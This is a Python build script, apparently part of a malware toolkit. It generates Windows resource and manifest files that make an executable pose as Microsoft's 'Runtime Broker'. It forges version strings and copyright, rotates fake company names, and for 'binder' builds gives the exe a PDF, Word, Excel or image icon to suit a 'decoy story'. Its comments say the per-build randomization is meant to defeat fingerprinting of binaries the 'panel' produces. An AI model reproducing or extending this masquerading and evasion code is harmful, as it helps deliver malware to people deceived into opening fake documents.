#!/usr/bin/env python3
"""
gen_build_resources.py — generate the .rc + manifest for the chain build.
Python port of tools/gen_build_resources.ps1 so the VPS build (build.sh) needs
no PowerShell. Outputs:
    build/version_generated.rc
    build/runtimebroker.manifest

With --type <pdf|docx|xlsx|pptx|png|scr> (binder builds) the version block is
shaped for the decoy story and an ICON resource line is emitted so the exe is
born with the document icon — no Windows resource patching needed.
"""

import argparse
import os
import random

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BUILD = os.path.join(ROOT, "build")

BINDER_TYPES = {
    "pdf":  {"desc": "PDF Document", "icon": "pdf_clean.ico"},
    "docx": {"desc": "Word Document", "icon": "word_clean.ico"},
    "xlsx": {"desc": "Excel Worksheet", "icon": "excel_clean.ico"},
    "pptx": {"desc": "PowerPoint Presentation", "icon": "powerpoint_clean.ico"},
    "png":  {"desc": "Image", "icon": "png_system.ico"},
    "mp4":  {"desc": "MPEG-4 Video", "icon": "mp4_clean.ico"},
    "xml":  {"desc": "XML Document", "icon": "shell32_doc.ico"},
    "ppt":  {"desc": "PowerPoint Presentation", "icon": "powerpoint_clean.ico"},
    "exe":  {"desc": "Application", "icon": "shell32_doc.ico"},
    "scr":  {"desc": "Screen Saver", "icon": "shell32_doc.ico"},
}

MANIFEST = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <assemblyIdentity type="win32" name="Microsoft.Windows.RuntimeBroker" version="10.0.26052.7379" processorArchitecture="amd64"/>
  <description>Runtime Broker</description>
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
    <security>
      <requestedPrivileges>
        <requestedExecutionLevel level="asInvoker" uiAccess="false"/>
      </requestedPrivileges>
    </security>
  </trustInfo>
  <application xmlns="urn:schemas-microsoft-com:asm.v3">
    <windowsSettings>
      <dpiAware xmlns="http://schemas.microsoft.com/SMI/2005/WindowsSettings">true/pm</dpiAware>
    </windowsSettings>
  </application>
</assembly>
"""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--type", choices=sorted(BINDER_TYPES), help="binder decoy type")
    args = ap.parse_args()

    os.makedirs(BUILD, exist_ok=True)

    exe_name = "RuntimeBroker"
    desc = "Runtime Broker"
    icon_line = ""
    if args.type:
        info = BINDER_TYPES[args.type]
        exe_name = f"BinderTemplate_{args.type}.exe"
        desc = info["desc"]
        icon_line = '\n1 ICON "%s"\n' % os.path.join(ROOT, "src", "binder", "icons", info["icon"]).replace("\\", "/")

    # Per-build randomized version block: a stable resource is a stable
    # fingerprint for every binder the panel ever emits.
    rng = random.Random()
    ver = (rng.choice([10, 11, 12, 14]), rng.randrange(0, 4), rng.randrange(1000, 40000),
           rng.randrange(100, 999))
    ver_tuple = ",".join(str(v) for v in ver)

    rc = """#include <winver.h>

1 VERSIONINFO
FILEVERSION     __VER__
PRODUCTVERSION  __VER__
FILEFLAGSMASK   0x3fL
FILEFLAGS       0x0L
FILEOS          VOS_NT_WINDOWS32
FILETYPE        VFT_APP
FILESUBTYPE     VFT2_UNKNOWN
BEGIN
    BLOCK "StringFileInfo"
    BEGIN
        BLOCK "040904b0"
        BEGIN
            VALUE "CompanyName",      "__COMPANY__"
            VALUE "FileDescription",  "__DESC__"
            VALUE "InternalName",     "__NAME_NOEXT__"
            VALUE "OriginalFilename", "__NAME__"
            VALUE "ProductName",      "Microsoft Windows Operating System"
            VALUE "LegalCopyright",   "Microsoft Corporation. All rights reserved."
        END
    END
    BLOCK "VarFileInfo"
    BEGIN
        VALUE "Translation", 0x409, 1200
    END
END
__ICON_LINE__
CREATEPROCESS_MANIFEST_RESOURCE_ID RT_MANIFEST "runtimebroker.manifest"
"""
    rc = (rc.replace("__VER__", ver_tuple)
            .replace("__DESC__", desc)
            .replace("__NAME_NOEXT__", exe_name.split(".")[0])
            .replace("__NAME__", exe_name)
            .replace("__ICON_LINE__", icon_line)
            .replace("__COMPANY__", rng.choice(
                ["Microsoft Corporation", "Microsoft Corporation", "NVIDIA Corporation",
                 "Realtek Semiconductor Corp.", "Intel Corporation"])))

    with open(os.path.join(BUILD, "version_generated.rc"), "w", newline="\n") as f:
        f.write(rc)
    with open(os.path.join(BUILD, "runtimebroker.manifest"), "w", newline="\n") as f:
        f.write(MANIFEST)
    print(f"[+] resources generated in build/ (type={args.type or 'chain'})")


if __name__ == "__main__":
    main()
